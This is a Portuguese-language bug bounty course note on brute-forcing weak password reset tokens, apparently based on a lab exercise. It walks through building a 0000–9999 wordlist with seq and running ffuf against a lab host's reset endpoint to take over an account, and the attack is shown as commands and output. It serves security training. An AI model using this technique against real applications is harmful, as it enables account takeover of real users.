---
tipo: curso
notion_id: 1c3b843c69aa81918193d66e9a8f0c54
fonte_url: https://app.notion.com/p/1c3b843c69aa81918193d66e9a8f0c54
titulo_original: Brute-Forcing Password Reset Tokens
caminho_original:
- GDS Defence
- Conteúdo
- Cursos
- Cursos
- Bug Bounty Course
- Bug Bounty Hunter Courses Notes
- Broken Authentication
- Broken Authentication Notes
tags_originais:
- Brute-Force Attacks
ultima_edicao_origem: '2025-03-27T17:41:29.708Z'
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/curso
- origem/gds-defence
- tema/autenticacao
- estudo/aula
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Cursos/Cursos/Bug Bounty Course/Bug Bounty Hunter Courses Notes/Broken Authentication/Broken Authentication Notes/Brute-Forcing Password Reset Tokens 1c3b843c69aa81918193d66e9a8f0c54.md
cobertura_conteudo: completa
responsavel: gds_area_14
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
areas_de_origem:
- 06 - Identidade e acesso
papel_estudo: aula
curso: Bug Bounty Course
modulo: Broken Authentication
areas_relacionadas:
- area/identidade-e-acesso
---
# Brute-Forcing Password Reset Tokens

[[14 - Red Team e avaliação de segurança/Cursos/Bug Bounty Course/00 - Curso - Bug Bounty Course#Broken Authentication|Bug Bounty Course]]  ·  [[06 - Identidade e acesso/Mapa - Identidade e acesso|Identidade e acesso]]

Tags: Brute-Force Attacks
Página: 5

### Ataques a Tokens de Redefinição de Senha Fracos

Muitas aplicações web implementam uma funcionalidade de recuperação de senha para o caso de um usuário esquecer sua senha. Essa funcionalidade geralmente depende de um token de redefinição de senha de uso único, que é transmitido ao usuário, por exemplo, via SMS ou e-mail. O usuário pode então autenticar-se usando esse token, permitindo-lhe redefinir sua senha e acessar sua conta.

Um token de redefinição de senha fraco pode ser quebrado por força bruta ou previsto por um atacante para assumir a conta de uma vítima.

### Identificando Tokens Fracos de Redefinição

Tokens de redefinição (na forma de um código ou senha temporária) são dados secretos gerados por uma aplicação quando um usuário solicita uma redefinição de senha. O usuário pode então alterar sua senha apresentando o token de redefinição.

Como os tokens de redefinição de senha permitem que um atacante redefina a senha de uma conta sem conhecer a senha, eles podem ser usados como um vetor de ataque para assumir a conta de uma vítima se implementados incorretamente. Fluxos de redefinição de senha podem ser complicados, pois consistem em vários passos sequenciais; um fluxo básico de redefinição de senha é mostrado abaixo:

![[99 - Anexos/GDS Defence/attachments/b75d6e8c-733b-4264-ae95-3fd8491f8e79/Untitled.png]]

[](https://app.notion.comimage)

Para identificar tokens fracos de redefinição, geralmente precisamos criar uma conta na aplicação web alvo, solicitar um token de redefinição de senha e então analisá-lo. Neste exemplo, vamos supor que recebemos o seguinte e-mail de redefinição de senha:

```perl
Olá,

Recebemos um pedido para redefinir a senha associada à sua conta. Para prosseguir com a redefinição da sua senha, siga as instruções abaixo:

1. Clique no seguinte link para redefinir sua senha: Clique

2. Se o link acima não funcionar, copie e cole o seguinte URL no seu navegador: http://weak_reset.htb/reset_password.php?token=7351

Observe que este link expirará em 24 horas, portanto, complete o processo de redefinição de senha o mais rápido possível. Se você não solicitou uma redefinição de senha, desconsidere este e-mail.

Obrigado.
```

Como podemos ver, o link de redefinição de senha contém o token de redefinição no parâmetro GET `token`. Neste exemplo, o token é `7351`. Dado que o token consiste apenas em um número de 4 dígitos, existem apenas 10.000 valores possíveis. Isso nos permite sequestrar as contas dos usuários solicitando uma redefinição de senha e então quebrando o token por força bruta.

### Ataque a Tokens Fracos de Redefinição

Usaremos `ffuf` para fazer força bruta em todos os possíveis tokens de redefinição. Primeiro, precisamos criar uma lista de palavras com todos os possíveis tokens de 0000 a 9999, o que podemos fazer com `seq`:

```bash
Gabriel D@htb[/htb]$ seq -w 0 9999 > tokens.txt
```

A flag `-w` preenche todos os números com zeros à esquerda, o que podemos verificar olhando as primeiras linhas do arquivo de saída:

```bash
Gabriel D@htb[/htb]$ head tokens.txt
0000
0001
0002
0003
0004
0005
0006
0007
0008
0009
```

Assumindo que há usuários atualmente no processo de redefinição de suas senhas, podemos tentar quebrar todos os tokens de redefinição ativos. Se quisermos atacar um usuário específico, devemos primeiro enviar um pedido de redefinição de senha para esse usuário para criar um token de redefinição. Em seguida, podemos especificar a lista de palavras no `ffuf` para fazer força bruta em todos os tokens de redefinição ativos:

```bash
Gabriel D@htb[/htb]$ ffuf -w ./tokens.txt -u http://weak_reset.htb/reset_password.php?token=FUZZ -fr "The provided token is invalid"
```

**Resultado:**

```yaml
[Status: 200, Size: 2667, Words: 538, Lines: 90, Duration: 1ms]
    * FUZZ: 6182
```

Ao especificar o token de redefinição no parâmetro GET `token` no endpoint `/reset_password.php`, podemos redefinir a senha da conta correspondente, permitindo-nos assumir a conta:

![[99 - Anexos/GDS Defence/attachments/79991f81-7d68-4ef9-85cf-5dbdd55e9129/Untitled.png]]
